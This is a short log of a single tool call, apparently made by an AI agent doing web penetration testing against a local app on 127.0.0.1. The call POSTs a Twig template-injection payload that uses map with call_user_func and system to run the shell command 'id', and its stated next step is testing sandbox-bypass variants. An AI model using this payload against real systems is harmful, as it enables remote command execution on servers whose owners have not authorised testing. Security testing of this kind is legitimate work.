# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察/sku_system.php是否回显命令执行结果或Twig报错差异","directly_call_identifier":"twig_sandbox_bypass_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"sku={{['id']|map('call_user_func','system')|join}}\u0026name=ssti_map_cuf_test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"},"next_movements":[{"id":"twig_sandbox_bypass_variants","op":"doing"}]}
```

